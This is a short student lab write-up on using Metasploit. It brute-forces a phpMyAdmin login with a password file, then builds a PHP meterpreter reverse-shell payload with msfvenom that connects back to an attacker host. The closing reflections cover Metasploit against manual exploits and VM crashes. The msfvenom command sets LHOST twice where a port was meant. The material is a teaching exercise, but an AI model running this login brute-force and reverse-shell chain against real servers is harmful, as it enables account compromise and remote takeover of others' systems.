### Metasploit usage
To get password
```bash
use auxiliary/scanner/http/phpmyadmin_login
set pass_file password.txt
set RHOSTS 10.0.5.28
set USERNAME gandalf 
set TARGETURI /phpmyadmin/
exploit
```
This will show which passwords for the phplogin were successful. 
Now to achieve a foothold, first upload a php file to the server using websfd
```bash
msfvenom -p php/meterpreter/reverse_tcp LHOST=10.0.99.42 LHOST=4444 -f raw -o 00.php
```
Now within msconsole
```bash
set LPORT 4444
set LHOST wg0
set RHOST 10.0.5.28
set PAYLOAD php/meterpreter/reverse_tcp
exploit
```
Now a session has been achieved, open a shell by typing "shell"
Metasploit makes everything simpler in theory if everything is done correctly but if you miss one of the few steps it can be hard to retrace and figure out what was done incorrectly. With the manually crafted exploits I felt that I was learning how the exploits actually worked whereas with Metasploit; it does everything for you. I didn't like that aspect of using it.

This lab was a struggle for me because my VM didnt want to comply with Metasploit. Everytime I tried running it my machine would freeze up and force restart. I had to go in vcenter manually and force restart the machine and it seemed to help. It was really annoying because everytime I would be close to finishing my VM would break and I would have to start from step 1.  